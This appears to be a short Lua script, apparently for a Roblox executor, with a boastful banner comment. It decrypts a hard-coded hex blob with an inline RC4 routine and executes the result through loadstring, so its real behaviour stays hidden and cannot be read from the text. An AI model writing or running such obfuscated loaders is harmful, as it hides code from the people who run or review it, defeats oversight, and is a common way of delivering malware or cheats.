--[[ ⚓ El Capitan on top ]]
local k="39c6e4496fad9403ca3246b9ffcbe07abddbf2fa31df5ae5332e4c073b6e589f"
local d="d5a48769e7d57bf45a61cadb989b8f2ddfa33851f8abf2bc5a34f6dec55d3728356ffeae8a12910ff44c03519a4e227914d755fcc9d821e2863122a722b228c44d23747d973272c14b589d93bf4cce1a662b62ba81347f3b2f3f9401de151bd9a9823d64dd74e0d0293d562a2ba07eba85ced327cef352333d8cfffbc67cff0036756c19e0223ec5b502bbd21cdf45be47df7d263b23bb19574838318e6aa8bac7c116375b49e5c73128fcdca765a72cbf383602a09e6efb58bd5e5c5294d5d09fe0c39c7250d0530579ac86eab933f21c2f5edbf2cd855c84ed08c42bea8c1f1f31f5e118b2567405333a07fad58d1a3ea9842fe6e7870b1003ba846dad3fec27e2d499da104ba5970c7f5bddc91f287d2856a3a388a0c8b2633b4662042f7f4b5811c53e7d8c309d7ecea027b9c574389e1c04d23fb1bc60d04b240447b9e30f8f42bab8cc3717d2c2f8dd8cfbb4374029115cb4cb88745361ecfae3fd0b7b2768686f4017ab1123ca80ab764783d5b3fa8d2ab664b8c584102d7708a222bf031d5a445b111ed1adeb231ac844"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
